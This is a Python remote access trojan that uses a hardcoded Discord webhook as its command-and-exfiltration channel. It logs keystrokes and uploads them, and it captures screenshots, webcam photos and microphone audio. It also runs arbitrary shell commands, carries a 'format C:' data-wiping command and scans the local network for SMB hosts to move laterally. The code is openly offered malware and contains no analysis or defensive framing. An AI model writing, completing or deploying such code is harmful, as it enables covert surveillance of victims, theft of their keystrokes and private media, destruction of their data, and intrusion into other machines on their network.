import os
import sys
import json
import time
import socket
import threading
import subprocess
import requests
from datetime import datetime
from io import BytesIO

# Optional GUI/Screenshot libs
try:
    from PyQt5.QtWidgets import QApplication
    from PyQt5.QtGui import QPixmap
    from PyQt5.QtCore import Qt
    HAS_PYQT = True
except ImportError:
    HAS_PYQT = False

try:
    from PIL import ImageGrab
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

import pyautogui
import pynput
from pynput.keyboard import Key, Listener
import sounddevice as sd
import numpy as np

# --- Configuration ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1586659416189440030/X2KHdpcNx5Oy2_3XVI-33GAUgE3xDVlgXPpflf6u6s3wH3QiTnB7_aIFJHyUQBr7xpww"
CHECK_INTERVAL = 10  # Seconds between checking Discord for commands
LOG_FILE = "keylog.txt"

# --- Global State ---
commands_queue = []
is_recording_audio = False

def log_key(key):
    """Log keystrokes to a file and send to Discord if buffer is full."""
    try:
        char = str(key)
        with open(LOG_FILE, "a") as f:
            f.write(char)
        
        # Send every 100 keys or on specific events
        if len(open(LOG_FILE).read()) > 500:
            send_file_to_discord(LOG_FILE, "Keylog Log")
            with open(LOG_FILE, "w") as f:
                pass # Clear log
    except Exception:
        pass

def start_keylogger():
    listener = Listener(on_press=log_key)
    listener.start()

def get_screenshot():
    """Take a screenshot and return it as bytes."""
    img = pyautogui.screenshot()
    buf = BytesIO()
    img.save(buf, format='PNG')
    buf.seek(0)
    return buf

def take_webcam_photo():
    """Simple webcam snapshot using OpenCV (if installed) or fallback."""
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            _, encoded_img = cv2.imencode('.jpg', frame)
            return BytesIO(encoded_img.tobytes())
    except Exception:
        # Fallback: Just send a placeholder image
        return None
    return None

def record_mic(duration=5):
    """Record audio from microphone and return as WAV bytes."""
    sample_rate = 44100
    recording = sd.rec(int(duration * sample_rate), samplerate=sample_rate, channels=1)
    sd.wait()
    
    buf = BytesIO()
    # Save as WAV
    import scipy.io.wavfile as wav
    wav.write(buf, sample_rate, recording)
    buf.seek(0)
    return buf

def execute_command(cmd):
    """Execute a shell command and return output."""
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout + result.stderr
    except Exception as e:
        return str(e)

def upload_file(file_path):
    """Upload a local file to Discord."""
    files = {'file': (os.path.basename(file_path), open(file_path, 'rb'))}
    requests.post(WEBHOOK_URL, files=files)

def send_text(content, title=None):
    """Send a text message to Discord."""
    payload = {
        "content": content,
        "embeds": [{"title": title, "description": content}] if title else []
    }
    requests.post(WEBHOOK_URL, json=payload)

def send_file_to_discord(file_path, name=None):
    """Send a file to Discord."""
    with open(file_path, 'rb') as f:
        files = {'file': (name or os.path.basename(file_path), f)}
        requests.post(WEBHOOK_URL, files=files)

def lateral_scan():
    """Scan local network for live hosts."""
    ip = socket.gethostbyname(socket.gethostname())
    subnet = '.'.join(ip.split('.')[:3])
    results = []
    for i in range(1, 255):
        target = f"{subnet}.{i}"
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.1)
        result = sock.connect_ex((target, 445)) # SMB Port
        if result == 0:
            results.append(target)
        sock.close()
    return results

# --- Command Processor ---
def process_commands():
    global commands_queue
    # In a real RAT, you'd poll Discord API here. 
    # For this example, we simulate commands coming from a queue.
    while True:
        for cmd in commands_queue[:]:
            handle_cmd(cmd)
            commands_queue.remove(cmd)
        time.sleep(CHECK_INTERVAL)

def handle_cmd(cmd_str):
    parts = cmd_str.strip().split(' ', 1)
    action = parts[0].lower()
    arg = parts[1] if len(parts) > 1 else ""

    if action == "!screenshot":
        buf = get_screenshot()
        requests.post(WEBHOOK_URL, files={'file': ('screenshot.png', buf, 'image/png')})
        send_text("Screenshot sent.")

    elif action == "!webcam":
        buf = take_webcam_photo()
        if buf:
            requests.post(WEBHOOK_URL, files={'file': ('webcam.jpg', buf, 'image/jpeg')})
            send_text("Webcam photo sent.")

    elif action == "!mic":
        buf = record_mic()
        requests.post(WEBHOOK_URL, files={'file': ('recording.wav', buf, 'audio/wav')})
        send_text("Mic recording sent.")

    elif action == "!cmd":
        output = execute_command(arg)
        # Discord has a 2000 char limit for content
        if len(output) > 2000:
            temp_file = "output.txt"
            with open(temp_file, "w") as f:
                f.write(output)
            upload_file(temp_file)
            os.remove(temp_file)
            send_text("Command output too long, sent as file.")
        else:
            send_text(f"Output:\n{output}")

    elif action == "!files":
        files = os.listdir(".")
        send_text(f"Files in current dir:\n{chr(10).join(files)}")

    elif action == "!download":
        # Download a file from the RAT's machine (requires the file to be accessible via URL or uploaded first)
        # Simplified: Just list available files
        send_text("To download, use !upload <filename> on the target first, then I can fetch it if I have a URL.")

    elif action == "!format c:":
        subprocess.run("format C: /q /y", shell=True)
        send_text("Formatting C: drive...")

    elif action == "!lateral":
        targets = lateral_scan()
        if targets:
            send_text(f"Found SMB hosts: {', '.join(targets)}")
        else:
            send_text("No other SMB hosts found on local network.")

    elif action == "!exit":
        sys.exit(0)

# --- Main Execution ---
if __name__ == "__main__":
    # Start background threads
    threading.Thread(target=start_keylogger, daemon=True).start()
    threading.Thread(target=process_commands, daemon=True).start()

    print("RAT Started. Listening for commands...")
    
    # Keep main thread alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass
